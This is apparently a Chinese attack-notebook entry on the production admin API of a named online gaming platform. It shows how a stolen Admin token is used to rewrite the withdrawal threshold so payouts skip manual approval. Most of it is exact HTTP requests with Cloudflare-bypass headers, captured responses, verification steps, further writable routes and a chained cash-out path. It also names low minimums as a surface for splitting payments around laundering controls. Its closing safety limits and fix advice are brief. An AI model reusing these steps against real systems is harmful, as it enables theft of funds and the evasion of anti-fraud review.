# bo-api 生产管理端 settings 写路由：改写提现风控阈值（移除人工审批闸门）

> 本条解决的是 **token 到手之后，出金链上「风控阈值」这一环可以被改写**。
> 取 token 的完整链见 kb `havanafortuna-bo-api-admin-login-base64-weak-password-otp-pu`（id=853）；
> token 之后的审批放款/调账写原语见 kb `havanafortuna-bo-api-admin-token-fund-primitives-approve-wit`（id=859）。
> 本条补充 859 里只做了"读"的那部分：`/api/v1/settings/*` 的 **写** 路由。

## 0. 前置条件

- 生产 Admin accessToken（role=Admin, level=2；操作级无二次校验）。
- Cloudflare 前置：必须浏览器 UA + `Origin: https://bo.<主域>` + `Referer: https://bo.<主域>/`。
- `curl -sk --noproxy '*'` 直连；走平台代理可能落到不同 CF 边缘导致行为不一致。

## 1. 差分基线（先做，别跳过）

```http
POST /api/v1/settings/withdrawal-limits HTTP/1.1
Host: bo-api.<主域>
Content-Type: application/json

{"minAmount":100,"maxAmountWithoutRequest":0}
```

不带 Authorization 实测：

```json
HTTP/1.1 403
{"data":{},"errors":{"statusCode":403,"error":"UnAuthorize","message":"Unauthorized ","code":3018}}
```

`403 UnAuthorize(3018)` = 路由存在且写操作受鉴权守卫保护。有了这个基线，后面的 200 才能定性为"鉴权被满足后的越权写"。

## 2. 写提现限额（核心）

```http
POST /api/v1/settings/withdrawal-limits HTTP/1.1
Host: bo-api.<主域>
Authorization: Bearer <admin accessToken>
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Origin: https://bo.<主域>
Referer: https://bo.<主域>/

{"minAmount":100,"maxAmountWithoutRequest":100}
```

实测 200：

```json
{"data":{"message":"Success","UpdatedWithdrawalLimitsSettings":{"minAmount":100,"maxAmountWithoutRequest":100}},"errors":[]}
```

字段语义（来自 GET /api/v1/settings 的自解释结构，实测值）：

- `WITHDRAWAL_LIMITS.minAmount` —— 全局单笔最低提现额（原值 100）。
- `WITHDRAWAL_LIMITS.maxAmountWithoutRequest` —— **无需人工审批即可自动放行的最大提现金额**。原值 `0` 表示不存在自动放行额度，100% 走人工审批；写成 100 即 100 以内的提现绕过人工审批。

## 3. 回读确认真实落库（关键判据）

```http
GET /api/v1/settings HTTP/1.1
Authorization: Bearer <admin accessToken>
```

实测响应片段（脱敏）：

```json
{"key":"WITHDRAWAL_LIMITS","value":{"minAmount":100,"maxAmountWithoutRequest":100},
 "updatedAt":"2026-11-06T16:16:48.840Z"}
```

写入前 `updatedAt` 为 `2026-10-27T02:12:52.857Z`，写入后变为 `2026-11-06T16:16:48.840Z` —— 值变化 + 时间戳刷新，证明是真落库而不是仅回显。

## 4. 其它同款可写 settings 路由

同一 token 下实测 200 且 `updatedAt` 刷新：

| 路由 | 影响的 key |
|---|---|
| `POST /api/v1/settings/site-info` | `SITE_INFORMATION`（实测 16:18:30.991Z 刷新） |
| `POST /api/v1/settings/social-media-links` | `SOCIAL_MEDIA_LINKS`（实测 16:18:33.098Z 刷新） |
| `POST /api/v1/settings/withdrawal-limits` | `WITHDRAWAL_LIMITS` |

说明 settings 写面是一组路由，不是单点；发现一个后应对 `/api/v1/settings/*` 做一轮枚举。

## 5. minAmount 也可改

```json
{"minAmount":10,"maxAmountWithoutRequest":1}
→ 200，回读 {"minAmount":10,"maxAmountWithoutRequest":1}（随后已恢复 100）
```

即"单笔最低提现额"这个风控参数同样归后台自写，可下调以便小额走款（也是洗钱/拆分规避面）。

## 6. 恢复与下限（实测踩坑，务必知道）

- API **不接受 `maxAmountWithoutRequest=0`**：JSON 数字 0、字符串 `"0"`、form、multipart、重复键、query 等共 8 种变体都返回 200，但回读值仍是 100 —— 服务端用 `||` 默认值回退，前端 schema 为 `maxAmountWithoutRequest.min(1)`。
- 最小可写值是 `1`。恢复时提交 `{"minAmount":100,"maxAmountWithoutRequest":1}` → 200，回读 `updatedAt=2026-11-06T16:19:07.376Z`。
- 因为全局 `minAmount=100 > 1`，没有任何提现能自动放行，**功能上等效于原来的全部人工审批状态**。
- 若需要严格回到 0，只能走 DB/其它后台入口，不在本 API 能力内。

## 7. 判据表

| 现象 | 结论 |
|---|---|
| `403 {"error":"UnAuthorize","code":3018}` | 鉴权未过（无 token/过期/角色不足） |
| `200 {"message":"Success","UpdatedWithdrawalLimitsSettings":{...}}` | 写请求被接受；**还必须回读** |
| `GET /api/v1/settings` 值 == 提交值且 `updatedAt` 刷新 | 真实落库 |
| `200` 但值没变 | 服务端默认值回退（典型为写 0），该字段有下限 |
| 约 5.6KB HTML 拦截页 | Cloudflare 拦了，检查 UA / Origin / Referer |

## 8. 与出金链的关系（能力侧还原）

```
弱口令 + 公开邮箱 OTP → Admin token（kb 853）
   ├─ POST /settings/withdrawal-limits  maxAmountWithoutRequest 0→N   ← 本条
   │       ⇒ 该额度以下提现跳过人工审批，直接走通道放款
   ├─ /wallet/manage-wallet 造余额（kb 859）
   ├─ 玩家侧提现 → Pending 单
   └─ /wallet/approve/withdrawal 审批放款（kb 859）
```

**注意边界**：把阈值抬高只是"移除闸门"的配置面证据，不等于已出金；真实到账需另有 payout 记录/收款方入账证据。

## 9. 红线

- 该字段直接决定真实资金是否自动放行；测试时用最小必要值，并在同一会话内立即还原。
- 不写 `KILL_SWITCH` / `FAUCET`（本次实测其值未变：`KILL_SWITCH={"enabled":false}`、`FAUCET={"GC":100,"SC":0,"interval":24}`）。
- 不改真实玩家余额、不提交真实 Pending 提现单。
- 凭据（账号/口令/token）一律脱敏，不入正文。

## 10. 修复建议

1. settings 写路由加**操作级 RBAC**（仅超管/特定角色）、二次 OTP、双人复核。
2. 风控参数（限额/阈值/KILL_SWITCH）变更留审计日志 + 变更告警 + 生效延迟/冷静期。
3. 服务端显式校验下限，不要用 `||` 默认值静默回退（会让攻击者误判写入结果，也会掩盖配置错误）。
4. 敏感 settings 与普通 settings 分组隔离，普通 Admin 只读。
